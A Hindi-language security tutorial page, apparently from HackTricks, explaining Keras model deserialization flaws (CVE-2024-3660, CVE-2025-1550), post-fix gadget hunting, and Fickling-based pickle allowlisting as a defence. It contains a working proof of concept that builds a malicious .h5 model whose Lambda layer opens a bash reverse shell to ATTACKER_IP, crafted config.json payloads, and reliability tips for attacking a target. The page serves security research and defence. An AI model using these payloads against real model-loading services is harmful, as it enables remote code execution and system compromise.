# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>Keras मॉडल डीसिरियलाइज़ेशन RCE और गैजेट हंटिंग

{{#include ../banners/hacktricks-training.md}}

यह पृष्ठ Keras मॉडल डीसिरियलाइज़ेशन पाइपलाइन पर व्यावहारिक शोषण तकनीकों का सार प्रस्तुत करता है, नेटिव .keras फ़ॉर्मैट के आंतरिक विवरण और अटैक सतह की व्याख्या करता है, और Model File Vulnerabilities (MFVs) तथा फ़िक्स के बाद के गैजेट खोजने के लिए शोधकर्ताओं को एक टूलकिट देता है।

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>.keras मॉडल फ़ॉर्मैट के आंतरिक विवरण

एक .keras फ़ाइल एक ZIP आर्काइव होती है, जिसमें कम-से-कम ये शामिल होते हैं:<sup>[[1]](#references)</sup>
- metadata.json – सामान्य जानकारी (जैसे, Keras संस्करण)
- config.json – मॉडल आर्किटेक्चर (प्रमुख अटैक सतह)
- model.weights.h5 – HDF5 में वेट्स

config.json रिकर्सिव डीसिरियलाइज़ेशन को संचालित करता है: Keras मॉड्यूल इम्पोर्ट करता है, क्लास/फ़ंक्शन का पता लगाता है और हमलावर-नियंत्रित डिक्शनरी से लेयर/ऑब्जेक्ट का पुनर्निर्माण करता है।<sup>[[1]](#references)</sup>

Dense लेयर ऑब्जेक्ट का उदाहरण:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

डीसिरियलाइज़ेशन में ये क्रियाएँ होती हैं:<sup>[[1]](#references)</sup>
- module/class_name keys से मॉड्यूल इम्पोर्ट करना और सिंबल का पता लगाना
- हमलावर-नियंत्रित kwargs के साथ from_config(...) चलाना या कंस्ट्रक्टर को इनवोक करना
- नेस्टेड ऑब्जेक्ट (एक्टिवेशन, इनिशियलाइज़र, कंस्ट्रेंट आदि) में रिकर्शन

ऐतिहासिक रूप से, इससे config.json तैयार करने वाले हमलावर को तीन प्रिमिटिव मिलते थे:<sup>[[1]](#references)</sup>
- कौन-से मॉड्यूल इम्पोर्ट किए जाएँ, इस पर नियंत्रण
- कौन-सी क्लास/फ़ंक्शन खोजे जाएँ, इस पर नियंत्रण
- कंस्ट्रक्टर/from_config को दिए जाने वाले kwargs पर नियंत्रण

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – Lambda-लेयर बाइटकोड RCE

मूल कारण:
- पुराने Lambda डीसिरियलाइज़ेशन में हमलावर-नियंत्रित marshaled कोड से Python फ़ंक्शन का पुनर्निर्माण किया जाता था: `func_load()` पेलोड को base64-डिकोड करता है, `marshal.loads()` को कॉल करता है और `FunctionType` बनाता है। Lambda को इनवोक किए जाने पर परिणामी फ़ंक्शन का बाइटकोड चलता है, और 2.13 से पहले के प्रभावित लोडर पुराने फ़ॉर्मैट के लिए safe-mode जाँच लागू नहीं करते थे।<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

नेटिव Keras v3 आर्काइव में, Lambda फ़ंक्शन को `__lambda__` ऑब्जेक्ट के रूप में दर्शाया जाता है, जिसके `code` फ़ील्ड में base64-एन्कोड किया हुआ marshaled कोड होता है:<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- नेटिव Keras v3 फ़ॉर्मैट के लिए Keras डिफ़ॉल्ट रूप से `safe_mode=True` लागू करता है। `Lambda` में सीरियलाइज़ किए गए Python लैम्ब्डा ब्लॉक किए जाते हैं, जब तक कि उपयोगकर्ता स्पष्ट रूप से `safe_mode=False` करके इसे बंद न करे; यह सुरक्षा पुराने फ़ॉर्मैट पर उसी तरह लागू नहीं होती।<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- पुराने फ़ॉर्मैट (पुराने HDF5 सेव) या पुराने कोडबेस में आधुनिक जाँचें लागू नहीं हो सकतीं, इसलिए पीड़ितों द्वारा पुराने लोडर इस्तेमाल किए जाने पर “डाउनग्रेड” शैली के हमले अब भी कारगर हो सकते हैं।

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Keras 3.0.0–3.8.x में मनमाने मॉड्यूल का आयात

मूल कारण:
- `_retrieve_class_or_fn` ने `config.json` से लिए गए हमलावर-नियंत्रित मॉड्यूल स्ट्रिंग पर `importlib.import_module(module)` का उपयोग किया।
- प्रभाव: एक विशेष रूप से तैयार किया गया `.keras` आर्काइव `Model.load_model()` से हमलावर द्वारा चुने गए Python मॉड्यूल और फ़ंक्शन आयात करवा सकता था। इससे आयात के समय दुष्प्रभाव और हमलावर-नियंत्रित आर्ग्युमेंट संभव थे, भले ही `safe_mode=True` हो।<sup>[[1]](#references)[[4]](#references)</sup>

एक्सप्लॉइट का विचार:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

सुरक्षा सुधार (Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- मॉड्यूल अनुमति-सूची: आयात केवल आधिकारिक इकोसिस्टम मॉड्यूल तक सीमित: keras, keras_hub, keras_cv, keras_nlp
- डिफ़ॉल्ट रूप से सुरक्षित मोड: safe_mode=True असुरक्षित Lambda सीरियलाइज़्ड-फ़ंक्शन लोडिंग को रोकता है
- बुनियादी प्रकार-जाँच: डीसीरियलाइज़ किए गए ऑब्जेक्ट अपेक्षित प्रकारों से मेल खाने चाहिए

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>व्यावहारिक शोषण: TensorFlow-Keras HDF5 (.h5) Lambda RCE

पुराने TensorFlow-Keras डिप्लॉयमेंट अब भी HDF5 मॉडल फ़ाइलें (`.h5`) स्वीकार कर सकते हैं। यदि कोई हमलावर ऐसा मॉडल अपलोड कर सकता है जिसे सर्वर बाद में लोड करता है या जिस पर अनुमान चलाता है, तो प्रभावित लोडर हमलावर-नियंत्रित Python वाला Lambda लेयर डीसीरियलाइज़ कर सकता है, जो इसके बाद एप्लिकेशन के मॉडल वर्कफ़्लो में निष्पादित हो सकता है।<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

एक दुर्भावनापूर्ण .h5 बनाने के लिए न्यूनतम PoC, जिसमें लक्ष्य द्वारा मॉडल चलाए जाने पर उसका Lambda रिवर्स शेल निष्पादित करता है:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

टिप्पणियाँ और विश्वसनीयता संबंधी सुझाव:
- ट्रिगर बिंदु फ़ॉर्मैट और वर्कफ़्लो के अनुसार बदलते हैं; संदर्भित लेख में पेलोड को प्रेडिक्शन के दौरान दो बार निष्पादित होते देखा गया। दुष्प्रभावों को दोहराए जाने योग्य मानें और पेलोड को इडेम्पोटेंट बनाएँ।<sup>[[7]](#references)</sup>
- वर्ज़न पिनिंग: सीरियलाइज़ेशन में असंगति से बचने के लिए पीड़ित के TF/Keras/Python वर्ज़न से मेल रखें। उदाहरण के लिए, यदि लक्ष्य Python 3.8 और TensorFlow 2.13.1 इस्तेमाल करता है, तो आर्टिफ़ैक्ट इन्हीं के अंतर्गत बनाएँ।<sup>[[7]](#references)</sup>
- त्वरित परिवेश प्रतिकृति:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- सत्यापन: os.system("ping -c 1 YOUR_IP") जैसा अहानिकर पेलोड निष्पादन की पुष्टि करने में मदद करता है (उदाहरण के लिए, tcpdump से ICMP देखें), फिर रिवर्स शेल पर जाएँ।<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>फ़िक्स के बाद अनुमति-सूची के भीतर गैजेट सतह

Keras मॉड्यूल अनुमति-सूची और सुरक्षित मोड के बावजूद, अनुमत कॉल करने योग्य ऑब्जेक्ट दुष्प्रभाव पैदा कर सकते हैं। उदाहरण के लिए, `keras.utils.get_file` URL से डाउनलोड करता है और फ़ाइल को कॉन्फ़िगर किए गए कैश स्थान पर लिखता है, इसलिए गैजेट विश्लेषण के लिए यह एक संभावित उम्मीदवार है।<sup>[[1]](#references)[[19]](#references)</sup>

उम्मीदवार Lambda कॉन्फ़िगरेशन (नियंत्रित परीक्षण में कॉल सिग्नेचर की पुष्टि करें):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

महत्वपूर्ण सीमा:
- `Lambda.call()` हमेशा मॉडल इनपुट को पहले स्थितिगत आर्ग्युमेंट के रूप में और कॉन्फ़िगर किए गए `arguments` को कीवर्ड आर्ग्युमेंट के रूप में पास करता है। `get_file` के लिए, वह स्थितीय मान `fname` भरता है; टेंसर/पाथ का मेल न होने पर डाउनलोड से पहले ही यह उम्मीदवार विफल हो सकता है, इसलिए इसके काम करने वाले गैजेट होने की गारंटी नहीं है।<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>AI/ML मॉडल के लिए ML पिकल इंपोर्ट की अनुमति-सूची (Fickling)

कई AI/ML मॉडल फ़ॉर्मैट (PyTorch `.pt`/`.pth`/`.ckpt`, joblib/scikit-learn आर्टिफ़ैक्ट और अन्य Python-नेटिव फ़ॉर्मैट) में Python पिकल डेटा एम्बेड होता है। ऊपर बताया गया पुराना Keras Lambda पाथ इसके बजाय मार्शल किए गए फ़ंक्शन बाइटकोड का उपयोग करता है, इसलिए यह डिसीरियलाइज़ेशन का एक अलग जोखिम है। पिकल ऑपकोड डिसीरियलाइज़ेशन के दौरान हमलावर-नियंत्रित व्यवहार चला सकते हैं, जिसमें मॉडल से छेड़छाड़ या RCE शामिल है, और साधारण स्कैनर नए या सूची में न दिए गए ख़तरनाक इंपोर्ट को पहचानने से चूक सकते हैं।<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

व्यावहारिक रूप से विफलता-सुरक्षित बचाव यह है कि Python के पिकल डिसीरियलाइज़र में हुक लगाएँ और अनपिकलिंग के दौरान केवल समीक्षा किए गए, हानिरहित ML-संबंधित इंपोर्ट की अनुमति दें। Trail of Bits का Fickling इस नीति को लागू करता है और हज़ारों सार्वजनिक Hugging Face पिकल से तैयार की गई, चुनी हुई ML इंपोर्ट अनुमति-सूची के साथ आता है।<sup>[[8]](#references)[[13]](#references)</sup>

“सुरक्षित” इंपोर्ट के लिए सुरक्षा मॉडल (शोध और व्यावहारिक अनुभव से निकली सहज समझ): पिकल द्वारा उपयोग किए जाने वाले इंपोर्ट किए गए प्रतीकों को एक साथ ये सभी शर्तें पूरी करनी चाहिए:<sup>[[8]](#references)</sup>
- कोड न चलाएँ या चलने का कारण न बनें (कोई कंपाइल किए गए/सोर्स कोड ऑब्जेक्ट, शेल कमांड चलाना, हुक आदि नहीं)
- मनमाने एट्रिब्यूट या आइटम प्राप्त या सेट न करें
- पिकल VM से अन्य Python ऑब्जेक्ट इंपोर्ट न करें और न ही उनके संदर्भ प्राप्त करें
- किसी भी द्वितीयक डिसीरियलाइज़र को सक्रिय न करें (जैसे, marshal, नेस्टेड पिकल), प्रत्यक्ष या अप्रत्यक्ष रूप से

प्रोसेस स्टार्टअप में यथासंभव जल्दी Fickling की सुरक्षा-सुविधाएँ चालू करें, ताकि फ़्रेमवर्क द्वारा किए गए किसी भी पिकल लोड (torch.load, joblib.load आदि) की जाँच हो:<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

संचालन संबंधी सुझाव:
- जहाँ ज़रूरत हो, आप हुक को अस्थायी रूप से बंद/फिर चालू कर सकते हैं:<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- यदि किसी विश्वसनीय मॉडल को रोक दिया जाए, तो प्रतीकों की समीक्षा करने के बाद अपने परिवेश के लिए अनुमति-सूची बढ़ाएँ:<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- यदि आप अधिक सूक्ष्म नियंत्रण चाहते हैं, तो Fickling सामान्य रनटाइम गार्ड भी उपलब्ध कराता है:<sup>[[9]](#references)</sup>
  - fickling.always_check_safety() सभी pickle.load() के लिए जाँच लागू करने हेतु
  - सीमित दायरे में जाँच लागू करने के लिए with fickling.check_safety():
  - एक बार की जाँच के लिए fickling.load(path) / fickling.is_likely_safe(path)

- जहाँ संभव हो, गैर-पिकल मॉडल फ़ॉर्मैट (जैसे, SafeTensors) को प्राथमिकता दें।<sup>[[15]](#references)</sup> यदि पिकल स्वीकार करना अनिवार्य हो, तो लोडर को न्यूनतम विशेषाधिकार के साथ, नेटवर्क से बाहर जाने की सुविधा के बिना चलाएँ और अनुमति-सूची लागू करें।

यह अनुमति-सूची-प्रथम रणनीति आम ML पिकल एक्सप्लॉइट पाथ को रोकने के साथ-साथ उच्च संगतता भी बनाए रखती है। ToB के बेंचमार्क में, Fickling ने कृत्रिम रूप से बनाए गए दुर्भावनापूर्ण फ़ाइलों में से 100% को चिह्नित किया और शीर्ष Hugging Face रिपॉज़ से लगभग 99% स्वच्छ फ़ाइलों को अनुमति दी।<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>शोधकर्ता टूलकिट

1) अनुमत मॉड्यूल में गैजेट की व्यवस्थित खोज

keras, keras_nlp, keras_cv, keras_hub में उम्मीदवार callable की सूची बनाएँ और उन callable को प्राथमिकता दें जिनके फ़ाइल/नेटवर्क/प्रक्रिया/पर्यावरण पर दुष्प्रभाव हों।<sup>[[1]](#references)</sup>

<details>
<summary>अनुमत Keras मॉड्यूल में संभावित रूप से खतरनाक callable की सूची बनाएँ</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) सीधा डीसिरियलाइज़ेशन परीक्षण (.keras आर्काइव की ज़रूरत नहीं)

स्वीकृत पैरामीटर जानने और दुष्प्रभाव देखने के लिए, गढ़े हुए डिक्शनरी सीधे Keras डीसिरियलाइज़र को दें।<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) विभिन्न संस्करणों और फ़ॉर्मैट की जाँच

Keras कई कोडबेस/युगों में मौजूद है, जिनमें सुरक्षा उपाय और फ़ॉर्मैट अलग-अलग हैं:<sup>[[1]](#references)</sup>
- TensorFlow का अंतर्निर्मित Keras: tensorflow/python/keras (पुराना, हटाया जाना निर्धारित)
- tf-keras: अलग से अनुरक्षित
- मल्टी-बैकएंड Keras 3 (आधिकारिक): नेटिव .keras पेश किया

प्रतिगमन या छूटे हुए सुरक्षा उपायों का पता लगाने के लिए, अलग-अलग कोडबेस और फ़ॉर्मैट (.keras बनाम पुराना HDF5) में परीक्षण दोहराएँ।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Keras मॉडल डीसिरियलाइज़ेशन में कमजोरियों की खोज (huntr ब्लॉग)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras PR #20751 – सीरियलाइज़ेशन में जाँचें जोड़ी गईं](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – Keras Lambda डीसिरियलाइज़ेशन RCE](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Keras में मनमाना मॉड्यूल इंपोर्ट (≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr रिपोर्ट – मनमाना इंपोर्ट #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr रिपोर्ट – मनमाना इंपोर्ट #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – TensorFlow .h5 Lambda RCE से root तक](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Trail of Bits ब्लॉग – Fickling का नया AI/ML पिकल फ़ाइल स्कैनर](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – AI/ML परिवेशों को सुरक्षित करना (README)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Fickling पिकल स्कैनिंग बेंचमार्क कॉर्पस](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Sleepy Pickle हमलों की पृष्ठभूमि](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [SafeTensors प्रोजेक्ट](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras 2 Lambda लेयर्स में मनमाना कोड इंजेक्शन संभव](https://kb.cert.org/vuls/id/253266)
- [17] [Keras Lambda लेयर का स्रोत कोड (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Keras Python यूटिलिटीज़ का स्रोत कोड (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras `get_file` API](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
